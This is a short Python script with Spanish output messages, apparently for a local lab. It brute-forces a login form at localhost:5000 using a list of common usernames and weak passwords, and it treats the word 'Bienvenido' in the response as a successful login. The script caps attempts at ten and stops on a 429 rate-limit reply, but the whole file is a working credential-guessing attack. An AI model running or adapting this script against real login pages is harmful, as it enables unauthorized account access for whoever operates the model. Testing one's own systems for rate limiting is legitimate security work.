import requests
import time

def brute_force_attack(url, usernames, passwords, max_attempts=10):
    session = requests.Session()
    attempt = 0

    for username in usernames:
        for password in passwords:
            if attempt >= max_attempts:
                print(f"Alcanzado el máximo de {max_attempts} intentos.")
                return

            data = {
                'username': username,
                'password': password
            }

            try:
                response = session.post(url, data=data)
                attempt += 1

                print(f"Intento {attempt}: Usuario: {username}, Contraseña: {password}")
                print(f"Código de estado: {response.status_code}")
                print(f"Respuesta: {response.text}")

                if 'Bienvenido' in response.text:
                    print(f"¡Éxito! Usuario: {username}, Contraseña: {password}")
                    return
                elif response.status_code == 429:
                    print("Detectado bloqueo por demasiados intentos.")
                    return
            
            except requests.RequestException as e:
                print(f"Error en la solicitud: {e}")
                return

            time.sleep(1)  # Pausa entre intentos para no sobrecargar el servidor

if __name__ == "__main__":
    login_url = "http://localhost:5000/login"
    usernames = ["david", "admin", "user", "test"]
    passwords = ["david", "password", "123456", "qwerty", "admin123"]

    brute_force_attack(login_url, usernames, passwords)